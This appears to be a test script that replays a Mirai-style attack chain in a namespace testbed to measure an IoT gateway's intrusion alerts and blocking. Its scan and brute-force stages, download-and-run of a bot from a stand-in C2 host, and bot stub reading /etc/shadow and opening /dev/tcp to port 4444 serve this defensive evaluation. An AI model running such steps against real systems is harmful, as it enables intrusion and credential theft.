#!/usr/bin/env bash
# SPDX-License-Identifier: GPL-2.0
# Mirai-style attack chain against the gateway, end to end. Shows which
# layer stops each stage and how fast. Needs the netns testbed:
#   sudo tests/eval/testbed_netns.sh up
#
#   stage          attacker / action                         expected alert
#   recon          10.99.0.5 SYN scan of ports 1-200          drop_port_scan
#   bruteforce     10.99.0.6 30 connections to telnet :23     drop_auth_bruteforce
#   (a login from a fresh address 10.99.0.7 is assumed to succeed)
#   dropper_exec   gateway downloads bot from 10.99.0.7 to    exec_from_writable_dir
#                  /tmp and runs it
#   cred_access    bot reads /etc/shadow                      sensitive_file_access
#   c2_connect     bot connects to 10.99.0.7:4444             suspicious_outbound_connect
#                                                             (+ XDP block of 10.99.0.7)
#   containment    10.99.0.7 pings the gateway                must fail
#
# The daemon is restarted for every run, so blocks do not carry over.
#
# Usage: sudo tests/eval/killchain.sh [-n RUNS] [-o OUT.csv]
# Output CSV: run,stage,expected,rule,severity,e2e_ms,pipeline_us,outcome
set -uo pipefail
. "$(dirname "$0")/lib/lib.sh"

RUNS=5
OUT=$RESULTS/killchain/killchain_$(date +%Y%m%d_%H%M%S).csv
while getopts "n:o:" o; do
    case $o in n) RUNS=$OPTARG ;; o) OUT=$OPTARG ;; *) exit 2 ;; esac
done
need_root
testbed_up || die "testbed is down: run tests/eval/testbed_netns.sh up"

SCAN_IP=10.99.0.5
BRUTE_IP=10.99.0.6
C2_IP=10.99.0.7
BOT=/tmp/iotgw-bot

WORK=$(mktemp -d /tmp/iotgw-kc.XXXX); chmod 755 "$WORK"
mkdir "$WORK/srv"
cat >"$WORK/srv/bot" <<EOF
#!/bin/bash
cat /etc/shadow >/dev/null
timeout 2 bash -c 'exec 3<>/dev/tcp/$C2_IP/4444' 2>/dev/null
exit 0
EOF

cat >"$WORK/cfg.yaml" <<EOF
stats_interval_sec: 60
net:
  interface: $GW_WAN_IF
  xdp_mode: generic
  rate_limit: {enabled: true, total_pps: 20000, syn_pps: 200, udp_pps: 5000, icmp_pps: 50}
  port_scan: {ports: 20, window_sec: 10}
  auth_bruteforce: {connections: 10, window_sec: 60, ports: [22, 23, 2323]}
  block_duration_sec: 30
host:
  watched_files: [/etc/shadow]
policy: {auto_block_c2: true, c2_block_duration_sec: 0}
EOF

cleanup() {
    stop_gw
    [ -n "${HTTP_PID:-}" ] && kill "$HTTP_PID" 2>/dev/null
    rm -f "$BOT"
}
trap cleanup EXIT

# attacker's web server for the bot binary
ip netns exec "$ATK_NS" python3 -I -m http.server --bind "$C2_IP" 8000 \
    --directory "$WORK/srv" >/dev/null 2>&1 &
HTTP_PID=$!
sleep 1

mkdir -p "$(dirname "$OUT")"
echo "run,stage,expected,rule,severity,e2e_ms,pipeline_us,outcome" >"$OUT"

record() {  # run stage expected result
    local outcome=TP
    [ "${4%%,*}" = none ] && outcome=FN
    echo "$1,$2,$3,$4,$outcome" | tee -a "$OUT"
}

for run in $(seq 1 "$RUNS"); do
    LOG=$WORK/iotgwd_run$run.log
    start_gw "$WORK/cfg.yaml" "$LOG"
    sleep 1

    off=$(log_size "$LOG"); t0=$(now_ms)
    syn_burst "$ATK_NS" "$SCAN_IP" "$GW_WAN_IP" 1 200 1 0.002
    record "$run" recon drop_port_scan \
        "$(wait_alert "$LOG" "$off" "$t0" 3 drop_port_scan src="^$SCAN_IP\$")"

    off=$(log_size "$LOG"); t0=$(now_ms)
    syn_burst "$ATK_NS" "$BRUTE_IP" "$GW_WAN_IP" 23 23 30 0.05
    record "$run" bruteforce drop_auth_bruteforce \
        "$(wait_alert "$LOG" "$off" "$t0" 3 drop_auth_bruteforce src="^$BRUTE_IP\$")"

    # download the bot (normal process, not suspicious) and run it from /tmp
    python3 -I -c 'import sys, urllib.request; urllib.request.urlretrieve(sys.argv[1], sys.argv[2])' \
        "http://$C2_IP:8000/bot" "$BOT" || die "bot download failed"
    chmod +x "$BOT"
    off=$(log_size "$LOG"); t0=$(now_ms)
    "$BOT"
    record "$run" dropper_exec exec_from_writable_dir \
        "$(wait_alert "$LOG" "$off" "$t0" 3 exec_from_writable_dir path="^$BOT\$")"
    record "$run" cred_access sensitive_file_access \
        "$(wait_alert "$LOG" "$off" "$t0" 3 sensitive_file_access path=/etc/shadow)"
    record "$run" c2_connect suspicious_outbound_connect \
        "$(wait_alert "$LOG" "$off" "$t0" 3 suspicious_outbound_connect dst="^$C2_IP\$" actions=xdp_block_remote)"

    if ip netns exec "$ATK_NS" ping -c 3 -W 1 -q -I "$C2_IP" "$GW_WAN_IP" >/dev/null 2>&1; then
        echo "$run,containment,c2_unreachable,c2_still_reachable,,,,FN" | tee -a "$OUT"
    else
        echo "$run,containment,c2_unreachable,c2_unreachable,,,,TP" | tee -a "$OUT"
    fi

    stop_gw
    cp "$LOG" "${OUT%.csv}_run$run.log"
    rm -f "$BOT"
    sleep 1
done

chmod 644 "$OUT" "${OUT%.csv}"_run*.log
echo
echo "results: $OUT"
awk -F, 'NR>1 {n[$2","$8]++} END {for (k in n) print k, n[k]}' "$OUT" | sort
